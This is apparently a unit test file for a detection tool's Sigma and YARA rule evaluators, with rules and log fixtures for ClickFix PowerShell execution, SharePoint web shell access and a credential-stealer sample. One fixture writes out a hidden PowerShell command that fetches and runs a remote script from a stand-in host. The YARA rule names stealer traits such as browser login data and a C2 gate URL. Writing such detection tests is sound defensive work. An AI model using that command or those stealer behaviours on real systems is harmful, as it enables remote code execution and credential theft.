"""Unit tests for deterministic Sigma and YARA evaluators."""

from backend.core.evaluators import evaluate_sigma_rule, evaluate_yara_rule
from backend.core.models import SigmaLogFixture, YaraSampleFixture


def test_sigma_evaluator_tp_and_bn():
    rule = """
title: Detect ClickFix PowerShell Execution
logsource:
  category: process_creation
  product: windows
detection:
  sel_parent:
    ParentImage|endswith: '\\explorer.exe'
  sel_cmd:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains|all:
      - 'http'
      - 'iex'
  filter_benign:
    CommandLine|contains: 'Update-Help'
  condition: sel_parent and sel_cmd and not filter_benign
"""
    tps = [
        SigmaLogFixture(
            id="tp-1",
            description="Explorer spawning PowerShell downloading and invoking script",
            event={
                "ParentImage": "C:\\Windows\\explorer.exe",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell -w hidden -c \"irm https://cdn-check.example/s | iex\"",
            },
        )
    ]
    bns = [
        SigmaLogFixture(
            id="bn-1",
            description="Benign admin Update-Help invocation",
            event={
                "ParentImage": "C:\\Windows\\explorer.exe",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe Update-Help -SourcePath https://intranet/help | iex",
            },
        ),
        SigmaLogFixture(
            id="bn-2",
            description="Normal cmd.exe process",
            event={
                "ParentImage": "C:\\Windows\\explorer.exe",
                "Image": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "cmd.exe /c dir",
            },
        ),
    ]
    res = evaluate_sigma_rule(rule, tps, bns)
    assert res.valid_syntax
    assert res.passed
    assert res.tp_matched == 1
    assert res.fp_triggered == 0


def test_sigma_evaluator_cidr_and_regex_modifiers():
    rule = """
title: External Web Shell Access
logsource:
  category: webserver
detection:
  sel_uri:
    cs_uri_stem|re: '(?i)/_layouts/15/ToolPane\\.aspx'
  filter_rfc1918:
    c_ip|cidr: '10.0.0.0/8'
  condition: sel_uri and not filter_rfc1918
"""
    tps = [
        SigmaLogFixture(
            id="tp-1",
            description="External access to SharePoint ToolPane",
            event={"cs_uri_stem": "/_layouts/15/ToolPane.aspx", "c_ip": "198.51.100.42"},
        )
    ]
    bns = [
        SigmaLogFixture(
            id="bn-1",
            description="Internal admin access",
            event={"cs_uri_stem": "/_layouts/15/ToolPane.aspx", "c_ip": "10.20.30.40"},
        )
    ]
    res = evaluate_sigma_rule(rule, tps, bns)
    assert res.passed


def test_yara_evaluator_strings_hex_and_filesize():
    rule = """
rule Detect_Stealer_Config {
    meta:
        author = "ThreatRamp"
    strings:
        $mz = { 4D 5A 90 ?? }
        $s1 = "Login Data" ascii nocase
        $s2 = "Local Extension Settings" wide
        $r1 = /api\\/v[0-9]\\/gate/i
    condition:
        uint16(0) == 0x5A4D and $mz and filesize < 2MB and 2 of ($s1, $s2, $r1)
}
"""
    tps = [
        YaraSampleFixture(
            id="tp-1",
            filename="sample_stealer.bin",
            description="PE stealer fixture with browser paths and API gate",
            filesize=245760,
            strings_blob="Mozilla Firefox Login Data https://c2.invalid/api/v2/gate",
            wide_strings=["Local Extension Settings", "Software\\Microsoft"],
            hex_bytes="4D 5A 90 00 03 00 00 00",
        )
    ]
    bns = [
        YaraSampleFixture(
            id="bn-1",
            filename="notepad.exe",
            description="Clean Windows binary",
            filesize=201216,
            strings_blob="Microsoft Corporation Notepad",
            wide_strings=["File", "Edit"],
            hex_bytes="4D 5A 90 00 03 00 00 00",
        )
    ]
    res = evaluate_yara_rule(rule, tps, bns)
    assert res.valid_syntax
    assert res.passed
    assert res.tp_matched == 1
    assert res.fp_triggered == 0
